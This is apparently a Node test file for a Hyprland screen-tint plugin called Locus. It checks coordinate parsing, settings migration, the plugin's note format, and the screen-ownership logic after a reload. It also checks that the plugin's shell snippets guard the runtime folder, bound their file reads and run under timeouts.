  assert.strictEqual(Model.locationRequest("34°3.13'N 118°14.62'W").kind, "coordinates", "degrees and decimal minutes")
})

test("nothing with a digit in it is ever sent to the city lookup", () => {
  // A position the parser can't read must not leak to the geocoder as a "city".
  for (const typed of ["34°03'08\" 118°14'37\"", "34°03'08\"N", "95°N 10°E", "34 03 61 N 118 14 37 W", "Berlin 10115",
    "34.05,-118.24,12", "lat 34.05 lon -118.24", "34,05 118,24"])
    assert.strictEqual(Model.locationRequest(typed), null, typed)
  assert.deepStrictEqual(Model.locationRequest("St. John's"), { kind: "city", query: "St. John's" })
})

test("Sundown's file, copied into the private state file, becomes settings without its coordinates passing through the synced file", () => {
  const sundown = { mode: "manual", manualOn: true, temperature: 2500, onTime: "20:00", latitude: 47.6, longitude: -122.3,
    override: { on: false, until: at(2026, 11, 22, 7) }, autoLocation: true }
  const loaded = Model.combineSettings(null, sundown)
  assert.strictEqual(loaded.migrate, true)
  assert.deepStrictEqual([loaded.settings.mode, loaded.settings.enabled, loaded.settings.temperature, loaded.settings.onTime],
    ["always", true, 2500, "20:00"])
  const parts = Model.splitSettings(loaded.settings)
  assert.ok(!JSON.stringify(parts.settings).includes("47.6"), "no coordinates in the synced file")
  assert.strictEqual(parts.state.latitude, 47.6)
  // Once there are settings of its own, a setting in the state file is ignored again.
  assert.strictEqual(Model.combineSettings({ temperature: 3000 }, { mode: "custom" }).settings.mode, "sun")
})

test("the code's version is the manifest's (a restart is due when they differ)", () => {
  const manifest = JSON.parse(fs.readFileSync(path.join(__dirname, "..", "manifest.json"), "utf8"))
  assert.strictEqual(Model.VERSION, manifest.version)
})

test("no native text inputs anywhere (Qt 6.12 reads the clipboard into them by itself)", () => {
  // QTBUG-149610 / omarchy#15083: an editable TextInput/TextField reads offered
  // clipboard text on every copy, unbounded; the marketplace blocks them. The
  // location field is LocationField.qml, a string drawn as plain Text.
  const qmlFiles = [".", "src"].flatMap((d) => fs.readdirSync(path.join(__dirname, "..", d)).filter((f) => f.endsWith(".qml")).map((f) => path.join(d, f)))
  assert.ok(qmlFiles.includes("Indicator.qml") && qmlFiles.includes(path.join("src", "LocationField.qml")) && qmlFiles.includes(path.join("src", "Panel.qml")), "found the QML files, root and src/")
  for (const file of qmlFiles) {
    const qml = fs.readFileSync(path.join(__dirname, "..", file), "utf8").split("\n")
    // Anywhere on a line, not only at its start (contentItem: TextInput { ...).
    qml.forEach((line, i) => assert.ok(!/\b(TextField|TextInput|TextEdit|TextArea)\s*\{/.test(line.replace(/\/\/.*$/, "")),
      file + ":" + (i + 1) + ": a native text input"))
  }
  const field = fs.readFileSync(path.join(__dirname, "..", "src", "LocationField.qml"), "utf8")
  // Its paste: bounded in time and size, its process group killed at the end.
  assert.ok(/"timeout", "-k", "1", "2"/.test(field) && /head -c ' \+ \(pasteMaxBytes \+ 1\)/.test(field)
    && /kill -KILL -- "-\$PPID"/.test(field), "the paste's limits")
  // And a deadline on wl-paste itself, which holds if the outer timeout is
  // killed outright (the field destroyed mid-paste).
  // (Not --foreground: wl-paste forks cat to read, and only a group of its
  // own takes both.)
  assert.ok(/'timeout -s KILL 2 wl-paste /.test(field), "wl-paste's own deadline, on its whole group")
})

test("Sundown's file isn't read at all (its import was dropped in 2.0.4)", () => {
  const service = fs.readFileSync(path.join(__dirname, "..", "src", "Service.qml"), "utf8")
  assert.ok(!/heliotrope/.test(service), "no reference to Sundown's file")
  const setup = service.slice(service.indexOf("id: settingsSetup"), service.indexOf("onExited", service.indexOf("id: settingsSetup")))
  assert.ok(!/cp |jq /.test(setup), "the setup only makes the two files")
})

test("the runtime folder is checked before its files are used, and the note's read is bounded", () => {
  // The marketplace reviewer's bar for files under XDG_RUNTIME_DIR: a private
  // folder (this user's, not a link, nobody else can write), a bounded read of
  // a regular file only, and no write that follows a link.
  const service = fs.readFileSync(path.join(__dirname, "..", "src", "Service.qml"), "utf8")
  assert.ok(/\[ -d "\$d" \] && \[ ! -L "\$d" \] && \[ -O "\$d" \] && chmod 700 "\$d"/.test(service), "the folder's checks")
  assert.ok(/\[ -f "\$n" \] && \[ ! -L "\$n" \] && \[ -O "\$n" \]; then head -c 128 "\$n"/.test(service), "the note's bounded read")
  assert.ok(!/readNow\(notePath\)/.test(service), "no blocking read of the note")
  // Every teardown write of the note goes through a new file renamed into place.
  const writes = service.match(/> "\$3[^"]*"/g) || []
  assert.ok(writes.length >= 3 && writes.every((w) => w === '> "$3.$$"'), "the teardown's note writes: " + writes.join(" "))
  // The deep red's base files too, and its script under a deadline.
  assert.strictEqual((service.match(/\["timeout", "10", "bash", (root\.)?shaderScript/g) || []).length, 2, "the shader script runs under a deadline")
  assert.ok(/rb\(\) \{ \[ -f "\$1" \] && \[ ! -L "\$1" \] && \[ -O "\$1" \] && head -c 4096/.test(service), "the teardown's bounded base read")
  const script = fs.readFileSync(path.join(__dirname, "..", "src", "warm-shader.sh"), "utf8")
  assert.ok(/read_base\(\) \{ \[\[ -f \$1 && ! -L \$1 && -O \$1 \]\] && head -c 4096/.test(script), "the script's bounded base read")
  assert.ok(/flock -w 5 9/.test(script) && /"\$base_file\.\$\$" && mv -f "\$base_file\.\$\$" "\$base_file"/.test(script), "the script's lock wait and base write")
  // One lock, on the runtime folder (an update replaces the script's file),
  // taken by the teardown before it reads the claim, and not done without it.
  assert.ok(/exec 9<"\$dir" && flock -w 5 9 \|\| exit 1/.test(script) && !/exec 9<"\$0"/.test(script), "the script locks its runtime folder")
  const off = service.slice(service.indexOf("readonly property string shaderOffScript"), service.indexOf("timeout 3 hyprctl eval \"hl.config", service.indexOf("readonly property string shaderOffScript")))
  assert.ok(/exec 9<"\$d"/.test(off) && off.indexOf("flock -w 12 9 || exit 0") >= 0 && off.indexOf("flock -w 12 9 || exit 0") < off.indexOf("claimCheck"), "the teardown: the folder's lock, then the claim")
})


test("the note a Locus keeps for the next one reads back as it was written", () => {
  const cases = [
    { shown: 2700, mine: true, dim: true, preview: false, outside: 0, was: 0 },
    { shown: 4000, mine: false, dim: false, preview: false, outside: 0, was: 0 },
    { shown: 2500, mine: true, dim: false, preview: true, outside: 4000, was: 0 },
    { shown: 3000, mine: true, dim: false, preview: true, outside: 0, was: 0 },
    { shown: 800, mine: true, dim: false, preview: false, outside: 0, was: 0 },
    { shown: 0, mine: true, dim: false, preview: false, outside: 0, was: 0 },
    { shown: 3000, mine: true, dim: false, preview: false, outside: 0, was: 4000 },
    { shown: 2500, mine: true, dim: true, preview: true, outside: 4000, was: 2700 }
  ]
  for (const record of cases) assert.deepStrictEqual(Model.parseNote(Model.noteText(record)), record)
  assert.strictEqual(Model.noteText(cases[2]), "2500 m 0 p4000\n")
  assert.strictEqual(Model.noteText(cases[6]), "3000 m 0 w4000\n")
  assert.strictEqual(Model.noteText(Object.assign({}, cases[0], { was: 2700 })), "2700 m 1\n", "the value before a send that equals it: left out")
  // Nothing, or text that isn't a note (2.0.1's development notes, a stray file): no note.
  for (const text of ["", "\n", "2700 0", "6500 0 p", "abc m 0", "2700 x 0", "2700 m 2", "2700 m 0 q", "2700 m 0 w", null, undefined])
    assert.strictEqual(Model.parseNote(text), null, JSON.stringify(text))
})

test("the first look after a reload or restart: whose the screen is, from the note (rule 1)", () => {
  const note = (shown, mine, extra) => Object.assign({ shown, mine, dim: false, preview: false, outside: 0, was: 0 }, extra || {})
  const own = (reading, record, level, want, profile) => Model.firstLook(reading, record, level, want, profile === undefined ? null : profile).own
  // The screen as the instance before left it: its own tint, mid-fade or settled.
  assert.strictEqual(own(2700, note(2700, true), 2700, true), true)
  assert.strictEqual(own(3400, note(3400, true), 3300, true), true, "mid-fade: what it last put there")
  assert.strictEqual(own(5000, note(4500, true, { was: 5000 }), 2700, true), true, "a send not answered when the shell went: the screen still at the value before it")
  // On a note of a tint set elsewhere, a value before means a give-back to it still in flight: see R13-L5 below.
  assert.deepStrictEqual(Model.firstLook(5000, note(4500, false, { was: 5000 }), 2700, true, null), { own: true, giveBack: 4500 })
  assert.strictEqual(own(6200, note(6200, true), 6150, true), true, "its barely warm warm-up start, above 6000K (R2-H2)")
  assert.strictEqual(own(1000, note(800, true), 800, true), true, "deep red reads 1000 (R4-F2)")
  // Set elsewhere, and still showing: left alone.
  assert.strictEqual(own(4000, note(4000, false), 2700, true), false, "Omarchy's toggle at 4000K (R1-M2)")
  assert.strictEqual(own(6500, note(6500, false), 2700, true), false, "turned off elsewhere (R3-H1)")
  assert.strictEqual(own(4000, note(2700, true), 2700, true), false, "changed elsewhere while no Locus looked")
  assert.strictEqual(own(4000, note(2700, true), 2700, false), false, "...Locus wanting neutral too")
  // A preview given back to a tint set elsewhere: never Locus's after (R3-M1).
  assert.strictEqual(own(4000, note(4000, false), 4500, true), false)
  // The screen back at Locus's own level is Locus's, whoever set it.
  assert.strictEqual(own(2700, note(4000, false), 2700, true), true)
  // Neutral while Locus wants neutral: nothing differs (6000K is 13 mireds from 6500K, not "near").
  assert.strictEqual(own(6500, note(6500, false), 6500, false), true)
  assert.strictEqual(own(6000, note(6000, false), 6500, false), true, "an off held through the morning identity profile, reloaded in the day")
  // The tolerance is 8 mireds: 4000K against a level of 3950K (3 mireds) is
  // Locus's, against 3800K (13 mireds) still set elsewhere (R13-L6).
  assert.strictEqual(own(4000, note(4000, false), 3950, true), true)
  assert.strictEqual(own(4000, note(4000, false), 3800, true), false)
  // A give-back to a tint set elsewhere cut off before it went out: the
  // preview still on screen is Locus's, and the tint comes back (R13-L5).
  assert.deepStrictEqual(Model.firstLook(2000, Model.parseNote("4000 t 0 w2000"), 6500, false, null), { own: true, giveBack: 4000 })
  assert.deepStrictEqual(Model.firstLook(2000, Model.parseNote("4000 t 0 w2000"), 2700, true, null), { own: true, giveBack: 4000 })
  // Locus's own deep red, judged as hyprsunset reports it (1000), with nothing else to go on.
  assert.strictEqual(own(1000, note(4000, false), 800, true), true)
  // hyprsunset reset since (restart, or its identity profile: exactly 6000K).
  assert.strictEqual(own(6000, note(2700, true), 2700, true), true, "a reset: Locus's night comes back")
  assert.strictEqual(own(6000, note(4000, false), 2700, true), true, "a reset ends a tint set elsewhere")
  assert.strictEqual(own(6000, note(6500, false), 2700, true), false, "a reset keeps an off set elsewhere (R9-M1)")
  assert.strictEqual(own(6000, note(6000, false), 2700, true, 6000), false,
    "an off set elsewhere already seen through the 07:00 identity profile stays off, not taken for the profile (R11-F2)")
  // A hyprsunset.conf temperature profile at night: hyprsunset restarted at it (R2-H2, R2-M1).
  assert.strictEqual(own(4000, note(2700, true), 2700, true, 4000), true)
  assert.strictEqual(own(4000, note(3400, true), 2700, true, 4000), true, "a profile value counts with any note")
  assert.strictEqual(own(4000, note(6500, true), 6500, false, 4000), false, "not while Locus wants neutral")
  // A value merely between what Locus last put there and its level now was set elsewhere: the note goes out with every send.
  assert.strictEqual(own(4000, note(6500, true), 2700, true), false, "removed in the day, 4000K set elsewhere, added back at night")
  assert.strictEqual(own(4000, note(2700, true), 6500, false), false)
  assert.strictEqual(own(4000, note(2700, true), 2700, true, 3500), false, "only the profile in effect (R9-L3)")
  assert.strictEqual(own(4000, note(4000, false), 2700, true, 4000), false,
    "a tint set elsewhere at the profile's value, still showing: still theirs (R12-L2)")
  // No note: a fresh login, or the update from 2.0.0 whose teardown cleared the night (R5-FF1).
  assert.strictEqual(own(6500, null, 2700, true), true)
  assert.strictEqual(own(6000, null, 2700, true), true)
  assert.strictEqual(own(4000, null, 2700, true), false, "a tint set elsewhere is still left")
  assert.strictEqual(own(2700, null, 2700, true), true)
  // A preview was showing: it's Locus's, and a tint it was shown over comes back (R7-F1, R6-F2).
  // The note has the preview's value from the moment it starts.
  const pv = (shown, outside) => note(shown, true, { preview: true, outside: outside || 0 })
  assert.deepStrictEqual(Model.firstLook(2500, pv(2500, 4000), 2700, true, null), { own: true, giveBack: 4000 })
  assert.deepStrictEqual(Model.firstLook(2500, pv(2500), 6500, false, null), { own: true, giveBack: 0 }, "a crash during a preview with Locus off")
  assert.deepStrictEqual(Model.firstLook(6000, pv(2500, 4000), 2700, true, null), { own: true, giveBack: 0 },
    "hyprsunset reset since: nothing left to give back")
  // A tint set elsewhere during the preview, unseen before the reload: left (R9-L2).
  assert.deepStrictEqual(Model.firstLook(4000, pv(2000), 6500, false, null), { own: false, giveBack: 0 })
  // The preview's send hadn't landed (a crash right as it began): the tint it was over is still there, and left.
  assert.deepStrictEqual(Model.firstLook(4000, pv(2500, 4000), 2700, true, null), { own: false, giveBack: 0 })
  // A slider drag's preview steps queued behind a slow answer: the screen at the step before the one in flight (R12-M1).
  assert.deepStrictEqual(Model.firstLook(2400, note(2100, true, { preview: true, was: 2400 }), 2700, true, null), { own: true, giveBack: 0 })
  // Back at Locus's own level, or neutral while it wants neutral: Locus's.
  assert.strictEqual(own(2700, pv(2000), 2700, true), true)
  assert.strictEqual(own(6500, pv(2000), 6500, false), true)
  // An unknown last value (hyprsunset never answered) claims nothing in between.
  assert.strictEqual(own(4000, note(0, true), 6500, true), false)
})
